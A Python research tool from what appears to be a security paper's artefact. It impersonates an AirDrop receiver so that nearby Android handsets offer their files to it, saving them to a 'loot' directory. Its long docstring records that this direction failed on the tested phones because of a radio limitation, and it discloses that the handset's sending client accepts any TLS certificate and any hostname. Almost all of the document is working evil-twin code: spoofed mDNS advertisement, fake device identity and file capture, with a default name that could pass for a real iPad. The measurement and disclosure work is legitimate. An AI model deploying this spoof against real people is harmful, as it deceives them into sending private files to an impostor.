#!/usr/bin/env python3
"""
======================================================================
THIS DIRECTION DID NOT SUCCEED. It is shipped because the negative is
the measurement, and because the paper states a falsifiable prediction
about the condition that would change it. Read "WHY THIS DIRECTION DOES
NOT CURRENTLY SUCCEED" below before running or citing anything here.
======================================================================

Impersonates the AirDrop receiver an Android handset looks for when its owner
opens the send pane, so that the handset offers its own file to us.

The tool advertises an AirDrop service, serves TLS with a certificate it
generates at start-up, and answers the three endpoints the handset's sender
side calls. /Discover returns a binary plist dictionary carrying
ReceiverComputerName, which must be non-empty, and Manufacturer, which is sent
explicitly so that the one sender-side filter present in the shipped code is
provably satisfied rather than accidentally satisfied. /Ask returns exactly the
two keys the sender reads. /Upload accepts the chunked cpio and gzip body and
writes it to a directory. Progress is reported as a ladder of numbered rungs,
so that a run which stops part way says exactly where it stopped: reaching rung
7 and no further is a different finding from reaching rung 11 and no further.

The tool exists because on the peer-to-peer route the handset is already trying
to reach a receiver that is not there. Given an injected peer, it resolves that
fabricated peer to the link-local address fe80::2:2ff:fe02:202, builds an
internal share target for it, and repeatedly attempts TCP to it. Those attempts
fail only because nothing listens at that address. This listens. The
ordinary-network route documented below is the same server reached by a
different discovery mechanism, and --addr is what selects between them.

It is deliberately not OpenDrop. OpenDrop's /Discover response omits
Manufacturer, which the sender-side parser reads at Lbtj;->a instruction 138.
That field defaults to "" when absent, and "" does not contain "Google", so
OpenDrop would in fact pass the filter; this tool sends the field explicitly so
that the filter is satisfied by construction and a failure elsewhere cannot be
confused with a failure there. OpenDrop also brings zeroconf, libarchive and
PIL, of which only the first is wanted here, and its zeroconf binding to a
link-local IPv6 address is the least reliable part of that stack.

WHY THIS DIRECTION DOES NOT CURRENTLY SUCCEED
  The blocking precondition is not in this tool and cannot be fixed here: the
  tested handsets cannot hold the infrastructure Wi-Fi association and the
  peer-to-peer link at the same time. Finding peers at all requires the
  peer-to-peer interface, and raising that interface takes the handset's Wi-Fi
  down, so the handset begins its search and leaves the network before it can
  see anything advertised on it.

  Both bands were tried, which separates the two candidate causes. With the
  handset's Wi-Fi on 5 GHz alongside the peer-to-peer link, a band conflict is
  possible and the handset logged:

      Mosey.A : Disconnect Wi-Fi because STA and mosey are running on the
                same band

  With the handset's Wi-Fi moved to 2.4 GHz, where a band conflict is
  impossible, it logged instead:

      Mosey.A : Disconnect Wi-Fi because DBS is not supported

  Two arrangements, two different reasons, one outcome, and between them they
  leave the radio as the only cause. The definitive run is
  outbound_20260819-175804: the handset was on 2437 MHz while the sharing
  service came up on channel 44, this tool bound the wildcard on 8770 and its
  mDNS announcement went out on the ordinary network, and the run was left up.
  The handset started its search twice and left the network twice. Nothing
  reached the socket and rung 7 was never taken. The second line above is from
  that run's paired handset log, at 17:59:15.125.

  The condition that would change the answer has a name in the shipped code.
  A handset whose radio holds both links reports it as:

      Channel hopping is supported

  Neither tested handset printed that line on either band, including a
  tri-band device with Multi-Link Operation, which was the one expected to
  print it. That is the falsifiable prediction: run this tool against a handset
  that does print it, and the direction should open. Until then, treat a run
  that reaches no rung as a confirmation of the radio result and not as a fault
  in this tool. Check the ladder before concluding anything: a run in which the
  server never bound, or in which the mDNS registration failed, is void rather
  than negative and the log says which.

  Two earlier failure modes are separate from the radio result and must not be
  mistaken for it. A host with no global IPv6 address cannot be reached at all,
  because the sender builds its URL as https://[address]:port in IPv6 bracket
  syntax with no IPv4 branch; go_outbound.sh refuses to start in that case. And
  passing a non-zero scope identifier with a global address is refused by
  macOS, which voided one run with errno 49; the wildcard bind attempted first
  by serve() exists to avoid it.

THE ASYMMETRY, WHICH MUST NOT BE BLURRED
  Two different findings about two different directions meet in this file and
  are easy to conflate.

    Inbound, which is not this tool: the receive server on the handset performs
    no client authentication. It requests no credential from whoever connects,
    which is why an unprivileged network host can place a file offer on the
    handset's screen. That is the paper's main result and it is measured
    elsewhere in this artefact.

    Outbound, which is this tool: the handset's sender-side client uses an
    accept-all trust manager. Its checkServerTrusted is a single instruction,
    its hostname verifier returns true for every name, and its SSLContext is
    initialised with null key managers so it holds no client key material and
    cannot present a client certificate. The consequence for this tool is
    narrow and purely practical: a certificate generated at start-up is
    accepted, no name has to match, and no client authentication will be
    attempted against us.

  The first is a property of the handset as a receiver. The second is a
  property of the handset as a sender. Neither implies the other, and neither
  should be described in the other's terms.

SAFETY
  This tool transmits. It advertises a fabricated AirDrop peer on the local
  network under a name of the operator's choosing, and that name appears in the
  device list of anybody nearby who opens their own send pane. It then serves
  TLS and accepts whatever file is sent to it, writing the body to disk. Run it
  only on a network you control, only where every person who might see the
  advertised name has agreed to the test, and only with a name that cannot be
  mistaken for a real device belonging to somebody else. Do not leave it
  running unattended. It writes received files to the loot directory in the
  clear; delete them when the run is over. It never scans, never injects a
  frame, and never contacts a device that has not first contacted it.

REQUIREMENTS
  Python 3.8 or later. Standard library for everything except the optional
  mDNS route: http.server, socketserver, ssl, plistlib, gzip, socket,
  threading. The zeroconf package is needed only for --mdns and its import is
  guarded, so the tool still runs without it. External binaries: openssl, used
  once to generate the certificate if none is present; bsdtar or cpio to
  unpack a received archive, and without either the archive is still saved
  whole. macOS or Linux.

  No root is required for the ports this tool uses. 8770 and 8771 are above
  1024 and bind unprivileged. Root is needed only for a port below 1024 or for
  the peer-to-peer interface route, which is why some recorded invocations
  carry sudo.

  Hardware for the outbound test as documented here: a laptop with a global
  IPv6 address on the same Wi-Fi network as the handset, and the handset. No
  Apple hardware and no monitor-mode radio. The peer-to-peer route instead
  needs a monitor-mode card and the interface bring-up chain, and is not the
  configuration these run records describe.

USAGE
    python3 evil_twin.py --iface <interface> --addr <address> \
        --ports 8770 --name "<display name>" --model <model> \
        --manufacturer "Apple Inc." --mdns --loot ./loot --certdir ./certs

  The reference outbound invocation, as go_outbound.sh issues it, with the
  address shown as an RFC 3849 documentation address:

    python3 evil_twin.py --iface en0 --addr 2001:db8::1 --ports 8770 \
        --name "NOT-A-REAL-DEVICE-1" --model MacBookPro18,3 \
        --manufacturer "Apple Inc." --mdns --loot ./loot --certdir ./certs

  A second pass, once the port the handset dials is known from its log:

    adb logcat | grep -o 'port [0-9]*'
    python3 evil_twin.py --iface awdl0 --ports 8770,34339 --loot ./loot

OUTPUT
  Timestamped lines on stdout, which should be tee'd, since there is no
  separate log file. The lines that carry the result are the RUNG lines and the
  ladder summary printed at start-up, after every upload and on exit:

    rung  7  inbound TCP reached our socket
    rung  8  TLS completed, HTTP request parsed
    rung  9  /Discover answered
    rung 11  /Ask answered, meaning the handset's owner chose to send to us
    rung 12  /Upload started
    rung 13  file on disk

  Rung 10 is not used here. It belongs to the inbound driver's numbering, where
  it marks the consent prompt appearing on the handset's screen; in this
  direction the handset's owner is the sender, so there is no counterpart.

  Received data is written to the --loot directory as upload-<timestamp>.cpio.gz
  alongside extracted-<timestamp>/ holding the unpacked files. The certificate
  and key are written once to --certdir and reused on later runs.
"""

import argparse
import datetime
import gzip
import http.server
import io
import json
import os
import plistlib
import shutil
import socket
import socketserver
import ssl
import subprocess
import sys
import threading
import time

CFG = {}
LOCK = threading.Lock()
RUNGS = {}


def log(msg):
    """Write one timestamped line to stdout, serialised and flushed.

    Arguments:
      msg  the message text.

    Returns None. The lock serialises writes because the server is threaded and
    two connections can log at once; the flush keeps the transcript usable when
    the output is piped to tee, which is how runs are recorded.
    """
    with LOCK:
        sys.stdout.write("%s  %s\n"
                         % (datetime.datetime.now().strftime("%H:%M:%S.%f")[:-3],
                            msg))
        sys.stdout.flush()


def rung(n, what):
    """Record that ladder rung `n` was reached, and announce it once.

    Arguments:
      n     the rung number. See the ladder in the module docstring.
      what  a description of what reaching it means in this run, which is
            stored and shown in place of the generic wording.

    Returns None. Only the first arrival at a rung prints, so a run with many
    connections does not bury the ladder in repeats, but the stored description
    is always updated to the most recent one.
    """
    with LOCK:
        first = n not in RUNGS
        RUNGS[n] = what
    if first:
        log("RUNG %-2d REACHED : %s" % (n, what))


# --------------------------------------------------------------------------
# certificate


def ensure_cert(certdir, cn):
    """Return paths to a certificate and key, generating them if absent.

    Arguments:
      certdir  directory to hold certificate.pem and key.pem. Created if it
               does not exist.
      cn       the subject common name, set to the advertised display name.

    Returns (cert_path, key_path).

    An existing pair is reused untouched, so repeated runs keep one identity.
    A new pair is self-signed, RSA 2048, valid 365 days. None of that has to
    satisfy a verifier: the handset's sender-side client accepts any
    certificate and any name, so the parameters only need to be ones OpenSSL
    and Python's ssl module will both load.

    Raises subprocess.CalledProcessError if openssl is missing or fails, which
    is deliberate: continuing without a certificate would produce a run that
    fails at the handshake for a reason unrelated to the measurement.
    """
    os.makedirs(certdir, exist_ok=True)
    cert = os.path.join(certdir, "certificate.pem")
    key = os.path.join(certdir, "key.pem")
    if os.path.exists(cert) and os.path.exists(key):
        return cert, key
    log("generating a self-signed certificate in %s" % certdir)
    subprocess.run(
        ["openssl", "req", "-newkey", "rsa:2048", "-nodes",
         "-keyout", "key.pem", "-x509", "-days", "365",
         "-out", "certificate.pem", "-subj", "/CN=%s" % cn],
        cwd=certdir, check=True,
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    return cert, key


# --------------------------------------------------------------------------
# plist bodies


# Sent as ReceiverMediaCapabilities, which the sender decodes as UTF-8. The
# field is optional and its content is not examined, so the minimum well-formed
# value is used.
MEDIA_CAPS = {"Version": 1}


def discover_response():
    """Build the binary plist body for a /Discover response.

    Returns the encoded bytes.

    The body must be a plist dictionary; the sender rejects any other top-level
    type. Fields, as read by the sender-side parser at Lbtj;->a instructions
    110 to 215:

      ReceiverComputerName       required and non-empty, otherwise the sender
                                 raises UnknownHostException("Empty device
                                 name") and drops the target.
      Manufacturer               optional, but if it contains the substring
                                 "Google" the target is dropped with "Skipping
                                 Google device". Sent explicitly here so the
                                 filter is provably satisfied.
      ReceiverModelName          shown alongside the name.
      ReceiverMediaCapabilities  optional data, decoded as UTF-8.

    No StatusCode, no nonce, no token and no certificate field is sent, because
    the sender reads none. That absence is itself part of the finding.
    """
    body = {
        "ReceiverComputerName": CFG["name"],
        "ReceiverModelName": CFG["model"],
        # MUST NOT contain the substring "Google".
        "Manufacturer": CFG["manufacturer"],
        "ReceiverMediaCapabilities":
            json.dumps(MEDIA_CAPS).encode("utf-8"),
    }
    return plistlib.dumps(body, fmt=plistlib.FMT_BINARY)


def ask_response():
    """Build the binary plist body for an /Ask response.

    Returns the encoded bytes.

    Exactly two keys, ReceiverComputerName and ReceiverModelName, which is all
    the sender reads from this response at Lbqi;->a. Sending more is harmless
    but sending fewer is not.
    """
    body = {
        "ReceiverComputerName": CFG["name"],
        "ReceiverModelName": CFG["model"],
    }
    return plistlib.dumps(body, fmt=plistlib.FMT_BINARY)


def describe_plist(raw):
    """Summarise a received plist body as one line for the transcript.

    Arguments:
      raw  the request body bytes.

    Returns a string: either an error note with the body length, a note that
    the top-level object is not a dictionary, or the keys and values joined by
    commas. Byte and list values are shown by size rather than content, so a
    large payload cannot flood the transcript.

    Raises nothing. An unparseable body is described, not rejected, because
    what the sender actually sent is the observation being made.
    """
    try:
        d = plistlib.loads(raw)
    except Exception as e:
        return "unparseable (%s), %d bytes" % (e, len(raw))
    if not isinstance(d, dict):
        return "not a dict: %r" % type(d)
    out = []
    for k, v in sorted(d.items()):
        if isinstance(v, bytes):
            out.append("%s=<%d bytes>" % (k, len(v)))
        elif isinstance(v, list):
            out.append("%s=[%d]" % (k, len(v)))
        else:
            out.append("%s=%r" % (k, v))
    return ", ".join(out)


# --------------------------------------------------------------------------
# HTTP


class Handler(http.server.BaseHTTPRequestHandler):
    """Serve the three AirDrop endpoints the sender calls, and record rungs.

    HTTP/1.1 with keep-alive, because the sender reuses one connection across
    /Discover, /Ask and /Upload. The server banner is set to an AirDrop one and
    the Python version suffix suppressed, so the response headers do not
    announce what is actually answering.
    """

    protocol_version = "HTTP/1.1"
    server_version = "AirDrop/1.0"
    sys_version = ""

    def log_message(self, fmt, *a):
        """Redirect the base class's request logging into our transcript.

        Arguments follow the base class: a printf-style format and its
        arguments. Returns None. Overridden so that every line in the run
        carries our timestamp and ordering rather than going to stderr.
        """
        log("http  %s" % (fmt % a))

    # ---- helpers
    def _respond(self, body, status=200, extra=None):
        """Send one complete response.

        Arguments:
          body    the response body bytes, possibly empty.
          status  HTTP status. Default 200.
          extra   optional dict of additional headers.

        Returns None. Content-Length is always sent, because the connection is
        kept alive and the sender needs to know where the body ends.
        """
        self.send_response(status)
        self.send_header("Content-Length", str(len(body)))
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        if body:
            self.wfile.write(body)

    def _read_body(self):
        """Read a Content-Length delimited request body.

        Returns the bytes, or b"" when the header is absent or zero.
        """
        n = int(self.headers.get("Content-Length") or 0)
        return self.rfile.read(n) if n else b""

    def _read_chunked(self):
        """Read a chunked transfer-encoded request body.

        Returns the reassembled bytes. /Upload arrives chunked, so the length
        is not known in advance and the body must be read chunk by chunk.

        Wire layout per RFC 7230: each chunk is a hexadecimal size, optionally
        followed by a semicolon and extensions, then CRLF, then that many
        bytes, then CRLF. A zero size ends the body and is followed by a final
        CRLF, which is consumed here.

        Raises nothing. A malformed size line ends the read and returns what
        was gathered, which is logged; a truncated body is more useful than an
        exception, because the partial archive still shows what was being sent.
        """
        out = bytearray()
        while True:
            line = self.rfile.readline()
            if not line:
                break
            try:
                size = int(line.strip().split(b";")[0] or b"0", 16)
            except ValueError:
                log("upload: bad chunk size line %r" % line[:40])
                break
            if size == 0:
                self.rfile.readline()
                break
            out += self.rfile.read(size)
            self.rfile.readline()
        return bytes(out)

    # ---- verbs
    def do_GET(self):
        """Answer any GET with a one-byte body. Returns None.

        Nothing in the protocol needs it; it exists so that a probe with curl
        confirms the server is up without disturbing the ladder.
        """
        self._respond(b"\n")

    def do_HEAD(self):
        """Answer any HEAD with an empty body. Returns None."""
        self._respond(b"")

    def do_POST(self):
        """Dispatch the three AirDrop endpoints and record the rungs reached.

        Returns None. Any other path is answered 400 and logged, so that an
        unexpected request is visible rather than silently absorbed.

        Reaching this method at all means TLS completed and a request parsed,
        which is rung 8. /Discover answered is rung 9; /Ask answered is rung
        11, and reaching it means the handset's owner has already chosen to
        send to us; /Upload is rung 12, with rung 13 recorded once the body is
        saved.
        """
        rung(8, "TCP + TLS established, first HTTP request seen")
        peer = self.client_address[0]
        log("POST %s from [%s]  headers: %s"
            % (self.path, peer,
               dict((k, v) for k, v in self.headers.items())))

        if self.path == "/Discover":
            body = self._read_body()
            log("  /Discover request body: %s" % describe_plist(body))
            resp = discover_response()
            self._respond(resp)
            rung(9, "/Discover answered as %r (manufacturer %r)"
                 % (CFG["name"], CFG["manufacturer"]))
            log("  -> now watch logcat for "
                "'Got successful discover response for target id'")
            log("  -> failure texts to grep for: 'Empty device name', "
                "'Skipping Google device', 'Failed to parse discover response "
                "plist', 'Failed to discover target %s, will retry'")

        elif self.path == "/Ask":
            body = self._read_body()
            log("  /Ask request body: %s" % describe_plist(body))
            try:
                d = plistlib.loads(body)
                files = d.get("Files") or []
                for f in files:
                    log("  offered: %r  %s bytes  type %s"
                        % (f.get("FileName"), f.get("FileSize"),
                           f.get("FileType")))
                CFG["last_ask"] = d
            except Exception:
                pass
            self._respond(ask_response())
            rung(11, "/Ask answered; the Pixel's user has already chosen to "
                     "send to us")

        elif self.path == "/Upload":
            rung(12, "/Upload started")
            if self.headers.get("Transfer-Encoding", "").lower() == "chunked":
                data = self._read_chunked()
            else:
                data = self._read_body()
            # Answer before unpacking, and ask for the connection to close, so
            # the sender is not left waiting on an extraction that may take
            # longer than its own timeout.
            self._respond(b"", extra={"Connection": "close"})
            self._save(data)

        else:
            log("  unexpected path %s" % self.path)
            self._respond(b"", status=400)

    # ---- loot
    def _save(self, data):
        """Write a received upload to disk and try to unpack it.

        Arguments:
          data  the raw request body: a gzip-compressed cpio archive.

        Returns None. The raw archive is always written first, under a
        timestamped name, so that a failed extraction never loses the evidence.
        Extraction is then attempted with bsdtar, which handles the compression
        and the cpio format together, and failing that with gzip plus cpio.
        Where neither is present, or both fail, the archive path and the
        command to open it by hand are logged.

        Rung 13 is recorded either way, distinguishing a file on disk from an
        upload body captured but not extracted. The ladder is printed
        afterwards so the transcript ends with the state of the run.
        """
        ts = time.strftime("%Y%m%d-%H%M%S")
        d = CFG["loot"]
        os.makedirs(d, exist_ok=True)
        raw = os.path.join(d, "upload-%s.cpio.gz" % ts)
        with open(raw, "wb") as fh:
            fh.write(data)
        log("  wrote %s (%d bytes)" % (raw, len(data)))

        outdir = os.path.join(d, "extracted-%s" % ts)
        os.makedirs(outdir, exist_ok=True)
        ok = False
        if shutil.which("bsdtar"):
            r = subprocess.run(["bsdtar", "-x", "-f", "-"], input=data,
                               cwd=outdir, capture_output=True)
            ok = r.returncode == 0
            if not ok:
                log("  bsdtar: %s" % r.stderr.decode(errors="replace")[:200])
        if not ok and shutil.which("cpio"):
            try:
                plain = gzip.decompress(data)
            except Exception:
                plain = data
            r = subprocess.run(["cpio", "-idmu", "--quiet"], input=plain,
                               cwd=outdir, capture_output=True)
            ok = r.returncode == 0
            if not ok:
                log("  cpio: %s" % r.stderr.decode(errors="replace")[:200])

        got = []
        for root, _, names in os.walk(outdir):
            for n in names:
                p = os.path.join(root, n)
                got.append("%s (%d bytes)" % (p, os.path.getsize(p)))
        if got:
            rung(13, "FILE ON DISK: " + "; ".join(got))
        else:
            log("  extraction failed; the archive itself is at %s "
                "(open it with: bsdtar -tvf %s)" % (raw, raw))
            rung(13, "upload body captured (%d bytes) but not extracted" %
                 len(data))
        _print_ladder()


class TLSServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    """Threaded IPv6 HTTPS server that records rung 7 on every accepted socket.

    IPv6 only, because the sender builds its URL in IPv6 bracket syntax and has
    no IPv4 branch. Threaded so that a slow upload does not block a second
    connection, and with daemon threads so an interrupted run exits promptly.
    Address reuse is allowed so a restart does not have to wait out TIME_WAIT.

    `ctx` is set by the caller after construction and holds the TLS context
    used to wrap each accepted socket.
    """

    address_family = socket.AF_INET6
    allow_reuse_address = True
    daemon_threads = True
    ctx = None

    def get_request(self):
        """Accept one connection and complete the TLS handshake on it.

        Returns (wrapped_socket, address) for the request handler.

        Records rung 7, inbound TCP reached our socket, before the handshake,
        so that a connection which then fails TLS is still visible as the
        handset having dialled us. That distinction is the whole point of the
        ladder.

        Timeouts: 20 seconds for the handshake, which is generous for a local
        network and bounds a peer that connects and then says nothing; 60
        seconds afterwards, because /Upload can legitimately take that long for
        a large file.

        Raises ssl.SSLError on a failed handshake and OSError on a socket
        error, both after logging; the server's handle_error suppresses the
        traceback that would otherwise follow.
        """
        sock, addr = self.socket.accept()
        rung(7, "inbound TCP from [%s]:%s" % (addr[0], addr[1]))
        try:
            sock.settimeout(20)
            tls = self.ctx.wrap_socket(sock, server_side=True)
            log("  TLS ok: %s %s" % (tls.version(), tls.cipher()))
            tls.settimeout(60)
            return tls, addr
        except ssl.SSLError as e:
            log("  TLS FAILED from [%s]: %s" % (addr[0], e))
            log("  (if this says 'unsupported protocol', Mosey's ConnectionSpec"
                " pinned a TLS version this OpenSSL will not serve)")
            try:
                sock.close()
            except OSError:
                pass
            raise
        except OSError as e:
            log("  socket error from [%s]: %s" % (addr[0], e))
            raise


    def handle_error(self, request, client_address):
        """Suppress the base class's traceback. Returns None.

        Every failure that matters has already been logged as a line in the
        transcript, and a traceback per failed handshake would make the ladder
        unreadable during a run.
        """
        pass


def serve(addr, port, scope, ctx):
    """Bind a TLS server on `port` and serve until the process ends.

    Arguments:
      addr   the specific IPv6 address to fall back to.
      port   the TCP port to listen on.
      scope  the interface scope identifier for `addr`.
      ctx    the TLS context to wrap accepted sockets with.

    Returns None. Blocks in serve_forever once bound, so callers run it on a
    thread.

    The wildcard :: is tried first and the specific address second. Two
    distinct faults make the specific bind fail, and the wildcard avoids both.
    A non-zero scope identifier is only meaningful for a link-local address,
    and macOS refuses the pair on a global one, which raises errno 49,
    EADDRNOTAVAIL. And a temporary IPv6 address can be deprecated between the
    moment it is read and the moment it is bound.

    Where neither bind succeeds there is no server, so nothing can reach the
    tool and the run cannot answer the question in either direction. That case
    is logged as void rather than negative, which matters because the failure
    is silent otherwise: the rest of the run proceeds and produces an empty
    ladder indistinguishable from a genuine negative.

    Raises nothing.
    """
    srv = None
    for where, spec in ((":: (wildcard)", ("::", port, 0, 0)),
                        ("[%s]" % addr, (addr, port, 0, scope))):
        try:
            srv = TLSServer(spec, Handler)
            log("listening on %s:%d" % (where, port))
            break
        except OSError as e:
            log("  bind to %s:%d refused: %s" % (where, port, e))
    if srv is None:
        log("  NO SERVER. Nothing can reach us, so this run cannot answer the")
        log("  question either way. Treat it as void and not as a negative.")
        return
    srv.ctx = ctx
    srv.serve_forever()


# --------------------------------------------------------------------------
# optional mDNS (second, independent discovery route)


def start_mdns(addr, port):
    """Advertise an _airdrop._tcp service over real mDNS on `addr`.

    Arguments:
      addr  the IPv6 address to advertise and to bind the responder to.
      port  the port to advertise.

    Returns the Zeroconf instance, so the caller can unregister on exit, or
    None when the package is absent or registration failed.

    The service instance name is 12 random hexadecimal characters, matching the
    form the real implementation uses. TXT records: the shipped implementation
    publishes only `flags`; `_dc` is what its sender side reads to choose the
    icon shown beside the name, where "1" is a phone and "2" a tablet.

    This is a second and independent discovery route, offered alongside the
    peer-to-peer one so that a run is not lost to a single mechanism. It is
    also the least reliable part of the stack, so a registration failure is
    logged and the run continues rather than aborting.

    Raises nothing.
    """
    try:
        from zeroconf import IPVersion, ServiceInfo, Zeroconf
    except ImportError:
        log("mdns: python-zeroconf not installed, skipping "
            "(pip3 install zeroconf)")
        return None
    import random
    sid = "%012x" % random.getrandbits(48)
    packed = socket.inet_pton(socket.AF_INET6, addr)
    info = ServiceInfo(
        "_airdrop._tcp.local.",
        "%s._airdrop._tcp.local." % sid,
        port=port,
        # Mosey publishes only `flags`. `_dc` is what its *sender* reads to
        # choose the icon: "1" -> phone, "2" -> tablet.
        properties={b"flags": b"136", b"_dc": b"2"},
        server="%s.local." % CFG["name"].replace(" ", "-"),
        addresses=[packed],
    )
    try:
        zc = Zeroconf(interfaces=[addr], ip_version=IPVersion.V6Only)
        zc.register_service(info)
        log("mdns: advertised %s._airdrop._tcp on %s:%d" % (sid, addr, port))
        return zc
    except Exception as e:
        log("mdns: registration failed (%s). This is the flakiest part of the "
            "stack; the injected Service Response TLV is the primary route, "
            "so carry on." % e)
        return None


# --------------------------------------------------------------------------


# The rungs this tool can reach, with their generic wording. Rung 10 is absent
# on purpose: it belongs to the inbound driver's numbering, where it marks the
# consent prompt appearing on the handset's screen, and this direction has no
# counterpart because the handset's owner is the sender here.
LADDER = {
    7: "inbound TCP reached our socket",
    8: "TLS completed, HTTP request parsed",
    9: "/Discover answered",
    11: "/Ask answered (user chose to send)",
    12: "/Upload started",
    13: "file on disk",
}


def _print_ladder():
    """Print every rung with whether it has been reached. Returns None.

    Called at start-up, after each upload and on exit, so the transcript always
    ends with the state of the run. The rung a run stops at is the measurement:
    an empty ladder and a ladder stopping at 7 are different findings.
    """
    log("---- ladder so far ----")
    for n in sorted(LADDER):
        mark = "REACHED" if n in RUNGS else "  ---  "
        log("  rung %-3d %s  %s" % (n, mark, RUNGS.get(n, LADDER[n])))
    log("-----------------------")


def main():
    """Parse arguments, start a server per port, optionally advertise, and wait.

    Returns None. Runs until interrupted, then unregisters the mDNS service and
    prints the final ladder.

    Two preconditions are checked before anything binds, both of which would
    otherwise produce a silent negative: a Manufacturer containing "Google",
    which makes the sender drop the target, and an empty name, which makes it
    raise UnknownHostException("Empty device name"). Either exits immediately
    with the reason.

    Raises SystemExit on those two checks and when no link-local IPv6 address
    can be found on the chosen interface.
    """
    p = argparse.ArgumentParser(
        description="Impersonate an AirDrop receiver so an Android handset "
                    "offers its own file to us. THIS DIRECTION DID NOT "
                    "SUCCEED on either tested handset: raising the "
                    "peer-to-peer interface takes the handset's Wi-Fi down "
                    "before it can see us. See the module docstring.")
    p.add_argument("--iface", default="awdl0",
                   help="Interface to derive the scope identifier from, and "
                        "the address from when --addr is omitted. Default "
                        "awdl0, the peer-to-peer interface. For the outbound "
                        "test over ordinary Wi-Fi, pass the Wi-Fi interface "
                        "instead, such as en0.")
    p.add_argument("--addr", default=None,
                   help="link-local address to bind; default = the first "
                        "link-local on --iface. For the outbound test pass the "
                        "host's global IPv6 address instead: the sender builds "
                        "its URL as https://[address]:port with no IPv4 "
                        "branch, so a host without a global IPv6 address "
                        "cannot be reached at all.")
    p.add_argument("--ports", default="8770,8771",
                   help="comma separated. Add the port you see the Pixel dial "
                        "in logcat: 'failed to connect to /fe80::... (port N)'. "
                        "Default 8770,8771, the documented AirDrop ports, one "
                        "server thread per port. Both are above 1024 and bind "
                        "unprivileged. go_outbound.sh passes 8770 alone.")
    p.add_argument("--name", default="Meeting Room iPad",
                   help="what the share sheet will show. Containing 'iPad' "
                        "also gets you the tablet icon. Default 'Meeting Room "
                        "iPad'. It is also the certificate's common name. "
                        "Choose something that cannot be mistaken for a real "
                        "device belonging to somebody else, and never leave it "
                        "empty: the sender rejects an empty name outright.")
    p.add_argument("--model", default="iPad13,4",
                   help="Model identifier reported as ReceiverModelName and "
                        "shown beside the name. Default iPad13,4. Cosmetic: "
                        "nothing in the sender's path depends on its value. "
                        "Change it to match whatever device the advertised "
                        "name claims to be.")
    p.add_argument("--manufacturer", default="Apple Inc.",
                   help="must NOT contain 'Google'. Default 'Apple Inc.'. The "
                        "sender drops any peer whose Manufacturer contains "
                        "that substring, with 'Skipping Google device'. Sent "
                        "explicitly so the one sender-side filter is provably "
                        "satisfied rather than accidentally satisfied. There "
                        "is no reason to change it.")
    p.add_argument("--loot", default="./loot",
                   help="Directory for received files, created on first "
                        "upload. Default ./loot. Contents are written in the "
                        "clear, so point it somewhere you will remember to "
                        "clear out. go_outbound.sh puts it inside the run's "
                        "own timestamped folder.")
    p.add_argument("--certdir", default="./certs",
                   help="Directory holding certificate.pem and key.pem. "
                        "Default ./certs. An existing pair is reused, so the "
                        "advertised identity stays stable across runs; delete "
                        "the directory to generate a fresh one.")
    p.add_argument("--mdns", action="store_true",
                   help="also advertise over real mDNS on the interface. "
                        "Default off. Required for the outbound test over "
                        "ordinary Wi-Fi, where mDNS is the only route by which "
                        "the handset can learn of us. Needs the zeroconf "
                        "package; without it the flag logs a note and the run "
                        "continues unadvertised.")
    a = p.parse_args()

    # Both checks exist so that a misconfigured run fails now, with the reason,
    # rather than later as an empty ladder that looks like a negative result.
    if "google" in a.manufacturer.lower():
        sys.exit("Manufacturer contains 'Google'; Mosey will drop the target "
                 "('Skipping Google device').")
    if not a.name:
        sys.exit("Empty name; Mosey raises UnknownHostException('Empty device "
                 "name').")

    CFG.update(name=a.name, model=a.model, manufacturer=a.manufacturer,
               loot=os.path.abspath(a.loot), iface=a.iface)

    addr = a.addr
    if addr is None:
        out = subprocess.run(
            ["ip", "-6", "-o", "addr", "show", "dev", a.iface, "scope", "link"],
            capture_output=True, text=True).stdout.split()
        addr = out[3].split("/")[0] if len(out) > 3 else None
    if not addr:
        sys.exit("no link-local IPv6 on %s. Is owl (or awdl_bridge.py) "
                 "running? Check: ip -6 addr show dev %s" % (a.iface, a.iface))
    scope = socket.if_nametoindex(a.iface)

    cert, key = ensure_cert(os.path.abspath(a.certdir), a.name)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    # TLS 1.2 floor: the sender's ConnectionSpec will not negotiate below it,
    # so offering less only produces handshake failures that look like the
    # measurement failing.
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    # No client certificate is requested or verified. The sender initialises
    # its SSLContext with null key managers and so holds no client key
    # material: asking for a certificate would fail the handshake for a reason
    # unrelated to what is being measured. This is a property of the handset as
    # a sender and says nothing about its receive path.
    ctx.verify_mode = ssl.CERT_NONE
    ctx.check_hostname = False
    ctx.load_cert_chain(cert, keyfile=key)

    log("evil twin up")
    log("  identity   : %r  model %r  manufacturer %r"
        % (a.name, a.model, a.manufacturer))
    log("  address    : %s%%%s (scope id %d)" % (addr, a.iface, scope))
    log("  loot       : %s" % CFG["loot"])

    # One server thread per port, all sharing one TLS context, so that a run
    # can cover both the documented ports and a session port observed in the
    # handset's log without a second invocation.
    ports = [int(x) for x in a.ports.split(",") if x.strip()]
    for port in ports:
        t = threading.Thread(target=serve, args=(addr, port, scope, ctx),
                             daemon=True)
        t.start()

    zc = start_mdns(addr, ports[0]) if a.mdns else None

    _print_ladder()
    log("waiting. Ctrl-C to stop.")
    try:
        while True:
            time.sleep(3600)
    except KeyboardInterrupt:
        pass
    finally:
        if zc:
            zc.unregister_all_services()
            zc.close()
        _print_ladder()


if __name__ == "__main__":
    main()
